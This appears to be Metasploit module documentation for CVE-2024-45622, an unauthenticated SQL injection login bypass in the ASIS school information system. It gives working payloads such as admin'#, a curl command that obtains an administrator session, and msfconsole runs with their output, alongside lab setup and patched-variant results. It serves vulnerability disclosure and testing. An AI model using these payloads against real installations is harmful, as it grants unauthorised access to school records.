## Vulnerable Application

ASIS (Aplikasi Sistem Sekolah) is an Indonesian school information system built on
CodeIgniter 3. Versions **3.0.0 through 3.2.0** pass the `username` parameter of the
administrator login form (`/asispanel/login/cek`) directly into a SQL query without
parameter binding. An unauthenticated attacker can supply a payload such as `admin'#`
together with any password, comment out the password comparison and obtain an
authenticated administrator session.

The vulnerability was assigned **CVE-2024-45622** (CVSS 3.1: 9.8) and is documented in:

- <https://nvd.nist.gov/vuln/detail/CVE-2024-45622>
- <https://github.com/advisories/GHSA-8hxv-6g4p-2w59>
- <https://packetstormsecurity.com/files/181355/ASIS-3.2.0-SQL-Injection.html>

A minimal ASIS 3.2.0-compatible login flow for testing (vulnerable, patched and decoy
variants) is available in the [atoz-nuclei-templates repository](https://github.com/atoz-chevara/atoz-nuclei-templates/blob/main/scripts/lab_asis.py):

```bash
python3 lab_asis.py
# {"mode": "vuln", "url": "http://127.0.0.1:8099"}
# {"mode": "patched", "url": "http://127.0.0.1:8100"}
# {"mode": "decoy", "url": "http://127.0.0.1:8101"}
```

The lab binds to `127.0.0.1` only and models the HTTP behaviour of ASIS 3.2.0 (login page,
`POST /asispanel/login/cek`, redirect to `/asispanel/home`, authenticated dashboard).

## Setup (vulnerable ASIS build)

ASIS (Aplikasi Sistem Sekolah) is a closed-source Indonesian school information system
distributed by its vendor; it is not published in public package repositories. To build a
reproducible vulnerable target, obtain **ASIS 3.0.0–3.2.0** from the vendor or an authorized
source and install it on a disposable host:

1. **Prerequisites:** PHP 7.2–8.1 with `mysqli`, `mbstring`, `curl` and `gd` (CodeIgniter 3
   requirements); MySQL 5.7+/MariaDB 10.3+; Apache or nginx with `mod_rewrite` /
   `try_files` for CI3 routing.
2. **Deploy:** extract the ASIS archive into a web root (e.g. `/var/www/html`) so that the
   login form is reachable at `/asispanel/login`. The `asispanel` directory holds the
   administration app; the database settings sit in
   `asispanel/application/config/database.php` (set host, database, user, password).
3. **Database:** create an empty database (e.g. `asis`) with `utf8mb4` and import the
   schema/seed shipped with the package (or run the vendor installer) so that the
   `users`/administrator table has one known account (default `admin`).
4. **Confirm the app is healthy:** open `http://<host>/asispanel/login` and log in through
   the form with the known credentials; a successful login redirects to
   `/asispanel/home`.
5. **Run the module** against the same base URL (see Verification Steps). A vulnerable
   build accepts `username=admin'#` with a random password and redirects to the dashboard.

If an ASIS 3.2.0 build cannot be obtained (vendor no longer distributes it or it is only
available to customers), the HTTP harness in
<https://github.com/atoz-chevara/atoz-nuclei-templates/blob/main/scripts/lab_asis.py>
reproduces the same login flow (GET `/asispanel`, POST `/asispanel/login/cek`, redirect to
`/asispanel/home`, dashboard markers) and can be used to exercise the module's detection
logic. The harness **does not execute SQL** — it models response behaviour only; it cannot
confirm the SQL injection itself, which requires a real ASIS database.

This module was validated against the harness (vulnerable, patched and decoy variants).
The vulnerability itself was confirmed during the original disclosure with a Burp request
captured against a **local ASIS 3.2.0 install** (`Host: localhost`, payload
`username=%27+or+0%3D0+%23%23`) — see the advisory linked above. The module was **not**
re-run against that install for this PR; the module testing in the pull request used the
harness variants listed under Results and evidence.

## Verification Steps

1. Start `msfconsole`.
2. `use auxiliary/gather/asis_ci3_sqli_auth_bypass`
3. `set RHOSTS <target>`
4. `set RPORT 80` (or the port serving ASIS; enable `SSL` for HTTPS)
5. `set TARGETURI /` (base path if ASIS is installed in a subdirectory)
6. `run`

Against a vulnerable ASIS 3.2.0:

```
msf6 auxiliary(gather/asis_ci3_sqli_auth_bypass) > run
[*] Running module against 127.0.0.1
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. ASIS login page detected
[*] Attempting an authentication bypass as 'admin' using username "admin'#"
[+] Authentication bypass successful, the administrator dashboard is accessible as 'admin'
[*] Auxiliary module execution completed
```

The bypass is also recorded as a vulnerability in the framework database
(`vulns` table, reference `CVE-2024-45622`).

## Options

| Option | Description |
| --- | --- |
| `TARGETURI` | Base path to ASIS. Default: `/` |
| `USERNAME` | Administrator username to impersonate. Default: `admin` |
| `INJECTION` | SQL injection suffix appended to the username. Default: `'#` (`'-- ` also works on MySQL 5.x/8.x when followed by a space) |

## Scenarios

### ASIS 3.2.0 (vulnerable)

```
msf6 > use auxiliary/gather/asis_ci3_sqli_auth_bypass
msf6 auxiliary(gather/asis_ci3_sqli_auth_bypass) > set RHOSTS 192.0.2.10
RHOSTS => 192.0.2.10
msf6 auxiliary(gather/asis_ci3_sqli_auth_bypass) > run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. ASIS login page detected
[*] Attempting an authentication bypass as 'admin' using username "admin'#"
[+] Authentication bypass successful, the administrator dashboard is accessible as 'admin'
[*] Auxiliary module execution completed
```

Confirming with curl before or after the module:

```bash
curl -i -s -c cookies.txt -X POST "http://192.0.2.10/asispanel/login/cek" \
  --data-urlencode "username=admin'#" \
  --data-urlencode "password=wrong" \
  --data "submit=LOGIN"
# HTTP/1.1 303 See Other
# Location: /asispanel/home
curl -s -b cookies.txt "http://192.0.2.10/asispanel/home" | grep -i "dashboard"
```

### ASIS 3.2.0 with the login query parameterised (patched)

```
msf6 auxiliary(gather/asis_ci3_sqli_auth_bypass) > run
[*] Running module against 192.0.2.11
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. ASIS login page detected
[*] Attempting an authentication bypass as 'admin' using username "admin'#"
[-] Auxiliary aborted due to failure: not-vulnerable: The login request was rejected with HTTP 200
[*] Auxiliary module execution completed
```

### Non-ASIS host

The `check` method fingerprints the ASIS login page (`Aplikasi Sistem Sekolah` plus a
form posting to `asispanel/login/cek`). Other web applications return
`The target does not appear to be running ASIS` and the module aborts.

## Confirmation

The module only reports success when the injected login is accepted **and** a subsequent
authenticated request to `/asispanel/home` returns a dashboard page (contains both a
logout link and dashboard/welcome markers). A response that merely reflects a "Logout"
string is not treated as a bypass, which avoids false positives on decoy login pages.
